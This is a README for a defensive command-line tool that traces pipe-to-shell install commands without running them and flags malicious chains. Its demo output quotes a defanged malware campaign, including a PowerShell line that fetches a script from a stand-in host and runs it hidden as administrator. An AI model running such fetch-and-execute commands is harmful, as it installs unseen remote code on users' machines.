# whatwillrun

**See what will really run before you paste a command.**

English · [Français](README.fr.md)

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.svg">
  <img src="docs/demo.svg" width="100%" alt="The camera falls into the command irm https://setup.example/ps | iex. Inside the address there is an encrypted PowerShell script, which hides a second one, which starts update.ps1 as administrator in a hidden window. That script is encrypted too: it tells the antivirus to ignore a folder and unpacks 1.exe there, a program unknown to VirusTotal. A STOP sign covers the screen, then the seven steps and four reasons are listed.">
</picture>

`irm … | iex` and `curl … | sh` run a page that you have not seen. That page often fetches another script, which fetches a program. whatwillrun follows the whole chain without running any of it, shows you each step and where it comes from, and gives one of three answers.

The picture above is a harmless copy of a real campaign, spread by fake GitHub projects. The site does not exist and the programs are a few zeros. The tool follows the original script down to its last program too.

<details>
<summary>The whole answer, as text</summary>

```text
STOP. Do not run this.

What will run
   1. your command
   2.   ps (PowerShell script)                 824 B
        https://setup.example/ps
   3.     PowerShell script hidden inside      185 B
   4.       update.ps1 (PowerShell script)     as administrator, in a hidden window, 848 B
            https://setup.example/encrypted/update.ps1
   5.         PowerShell script hidden inside  522 B
   6.           7za.exe (program)              102 B, unknown to VirusTotal
                https://setup.example/encrypted/7za.exe
   7.           1.exe (program)                214 B, unknown to VirusTotal, in 1.zip
                https://setup.example/encrypted/1.zip

Why
  - contains encrypted code, with its key, that is decrypted and run (step 2, line 1)
      Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile', '-Command', 'irm -Uri "https://setup.example/encrypted/update.ps1" -UserAg…
  - tells the antivirus to ignore a folder, then runs a program from it (step 5, line 8)
      C:\Users\user\AppData\Local\Temp\svc_<?>\7za.exe
  - runs in a hidden window (step 3, line 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex
  - opens an archive whose password is written in the script, which blinds the antivirus (step 5, line 8)
      https://setup.example/encrypted/1.zip (1)

Good to know
  - asks for administrator rights (step 3, line 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex

Where it comes from
  - setup.example

Not checked
  - 6. 7za.exe: I neither opened nor ran it, and nobody vouches for it: https://www.virustotal.com/gui/file/49b33cab77937532fd45e7ad1f43b30522bd249b12bd7206c0f6377416ba4dbe
  - 7. 1.exe: the archive is protected or of a kind that I do not open

What to do
  Close the page that gave you this. Already ran it? Type: whatwillrun --infected
```

</details>

## Install

You need [uv](https://docs.astral.sh/uv/) (or pipx) and Python 3.11 or later. It works on Windows, macOS and Linux.

```sh
uv tool install git+https://github.com/a12-shift/whatwillrun
```

## Use

Type `whatwillrun`, paste the command, press Enter on an empty line:

```console
$ whatwillrun
Paste the command, then press Enter on an empty line. It will be read, never run.
```

This is the best way with a command that you do not trust, because nothing in it can reach your terminal. When you give the command directly, put it between quotes: without them, your terminal runs what comes after the `|`.

It also takes an address, a GitHub project, a file or a SHA-256 fingerprint:

```sh
whatwillrun "curl -fsSL https://bun.sh/install | bash"
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

| Answer | Exit code | Meaning |
|---|---|---|
| STOP | 2 | It does something that an ordinary installer has no reason to do. |
| CHECK FIRST | 1 | One thing is odd, or a step could not be followed. The answer says which. |
| NOTHING FOUND | 0 | Every step was followed or recognised, and nothing stood out. This is not a guarantee. |

Exit code 3 means that the check itself failed. `--json` prints the full report, `--offline` contacts nobody, `--lang fr` answers in French, and `--infected` tells you what to do if you already ran the command.

The tool never says "safe". It cannot know that.

### When you want to know why

A STOP on a program can be a mistake: antivirus engines often report honest tools. `--deep` looks for the reason of the alarm.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

It looks at how many of the big engines agree, whether the name they give is the name of the project itself, and whether the file was published by the account that published the older versions. If all of this explains the alarm, the STOP becomes CHECK FIRST, with the explanation: this is a dangerous tool, but an honest one, or a false alarm. It never becomes NOTHING FOUND.

Some things never reassure it, because I measured that malware has them too: a valid signature, a sandbox that says "harmless", no detection on a file that nobody has seen or on an archive that nobody could open. And what is written in a script (antivirus turned off, passwords stolen) is never lifted, whoever wrote it.

## What it can follow

- PowerShell, sh and bash, and batch files. The scripts are never run: the tool works out the variables, the conditions, the functions and what `sed`, `grep` or `awk` would print, then follows the addresses it finds.
- Code hidden in base64, gzip, XOR, AES or numbers, and commands cut in pieces to escape a search.
- Pages that fill your clipboard and ask for "Windows + R" (ClickFix), mshta, DNS and finger tricks, programs loaded in memory.
- Programs and archives. It compares their fingerprint with VirusTotal and MalwareBazaar if you give it their keys, or with the free register of Team Cymru, and shows how old and how followed the GitHub project is. When nobody knows a program yet, it looks for it in the catalogue of winget: is it the very file that Microsoft lists, or does it come from the place where its publisher puts its programs?

All the signals, with their weight, are in [docs/signals.md](docs/signals.md).

## How often it is right

I ran it on the install commands of 103 known projects (uv, Rust, Homebrew, Docker, Scoop…) and on 55 harmless copies of known attacks that I wrote from public descriptions. Then I gave it, with a key for VirusTotal, the fingerprints of 115 official programs and of 135 files that security companies published as malicious. The last rows are 100 other Windows installers and 100 malware of the last two days, without any key.

| | Number | STOP | CHECK FIRST | NOTHING FOUND |
|---|--:|--:|--:|--:|
| Installers used while writing the tool | 41 | 0 | 5 | 36 |
| Installers never seen before, **first try** | 62 | 1 | 19 | 42 |
| The same 62, after my corrections | 62 | 0 | 10 | 52 |
| Copies of attacks, **first try** | 55 | 11 | 34 | 10 |
| The same 55, after my corrections | 55 | 44 | 11 | 0 |
| Official programs, by fingerprint, **first try** | 75 | 1 | 18 | 56 |
| Malicious files, by fingerprint, **first try** | 95 | 52 | 42 | 1 |
| The same 95, after my correction | 95 | 52 | 43 | 0 |
| Other official archives, **first try** | 40 | 1 | 21 | 18 |
| Other malicious archives, **first try** | 40 | 19 | 21 | 0 |
| The same 115 official files, with the catalogue of winget | 115 | 2 | 19 | 94 |
| The same 135 malicious files, with the catalogue of winget | 135 | 71 | 64 | 0 |
| Windows installers, without a key, **first try** | 100 | 0 | 42 | 58 |
| The same 100, after my corrections | 100 | 0 | 34 | 66 |
| Malware of the last two days, without a key, **first try** | 100 | 7 | 93 | 0 |

Look at the "first try" rows to know what to expect from a script the tool has never met. They include one false alarm (winutil), three installers where it answered NOTHING FOUND after missing a step, ten attacks and one fake game that it did not see. I corrected those, so the other rows are flattering. Two official programs that many antivirus engines report still get STOP. When nobody knows a file yet, the best answer you can get is CHECK FIRST. The details and the raw results are in [docs/measures.md](docs/measures.md), and `python bench/run.py attacks` does it again on your computer.

## What it does not do

- It does not open programs. If the only thing wrong is inside a new `.exe`, you get "unknown to VirusTotal", which is a reason to wait, and no more.
- It trusts the site of a publisher that winget has known for a year. If that site was hacked this morning, the new file looks normal. The answer says so.
- npm, pip, winget or Docker packages are named, not opened. [GuardDog](https://github.com/DataDog/guarddog) does that for npm and PyPI.
- In Python, JavaScript and VBScript it only searches for known signs.
- It does not recognise every copy of a known project. `--deep` warns you when a project takes the name of a much better known one, but a copy can choose another name.
- A site can send me one page and send you another. The tool asks twice, as the command and as a browser, and tells you when the answers differ, but a careful attacker can still choose by country or by hour.

## Who is contacted

| Who | What they receive | When |
|---|---|---|
| The sites written in the command and its scripts | An ordinary request, with your IP address and the name of the program that would ask for it (PowerShell, curl, a browser) | Always, except with `--offline` |
| GitHub | The names of the projects met on the way. With `--deep`, a search for projects of the same name | Same |
| VirusTotal | Fingerprints, never files | Only if you set `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), a collection of malware | Fingerprints of programs, never files | Only if you set `ABUSECH_AUTH_KEY`, when VirusTotal has not already recognised a malware |
| [Team Cymru](https://hash.cymru.com/), through the DNS of Cloudflare | Fingerprints of programs, never files | When VirusTotal has no key, no answer left for today or has never seen the file |
| [winget](https://github.com/microsoft/winget-pkgs), the catalogue of Microsoft | A download of its index (4 MB), then the pages of up to four packages with a similar name. GitHub is asked how old a package is | When no engine reports a program and nobody vouches for it |

Nothing else leaves your computer and there are no statistics. Nothing is written on your disk. The owner of a trap can see that somebody looked at it.

The three keys are free and optional, and are read from the environment: `VT_API_KEY` for [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key), `ABUSECH_AUTH_KEY` for [MalwareBazaar](https://auth.abuse.ch/) (its rules only allow a non-commercial use), `GITHUB_TOKEN` to ask GitHub more than 60 questions an hour.

## With Claude Code

The repository is also a plugin. It tells Claude to check a command before suggesting that you run it, and when you ask "can I install this?". Claude may make the answer stricter, never softer.

```text
/plugin marketplace add a12-shift/whatwillrun
/plugin install whatwillrun@whatwillrun
```

## Other tools

I looked for one that took any command and followed it to the end, and did not find it. These do neighbouring jobs:

- [GuardDog](https://github.com/DataDog/guarddog) looks inside PyPI and npm packages.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) and [repo-forensics](https://github.com/alexgreensh/repo-forensics) read agent skills and MCP servers.
- [lurecheck](https://github.com/sadougu/lurecheck) recognises fake GitHub projects.
- [aeppo](https://github.com/emanuellzoe/aeppo) examines a project before you open it, and what is already installed.

## Help

A wrong answer is the most useful thing you can send me: [open an issue](https://github.com/a12-shift/whatwillrun/issues/new/choose) with the command. [CONTRIBUTING.md](CONTRIBUTING.md) explains how the code is organised. For a way to fool the tool, see [SECURITY.md](SECURITY.md).

[MIT](LICENSE). The pictures use the font JetBrains Mono, under the [Open Font License](docs/font-license.txt).
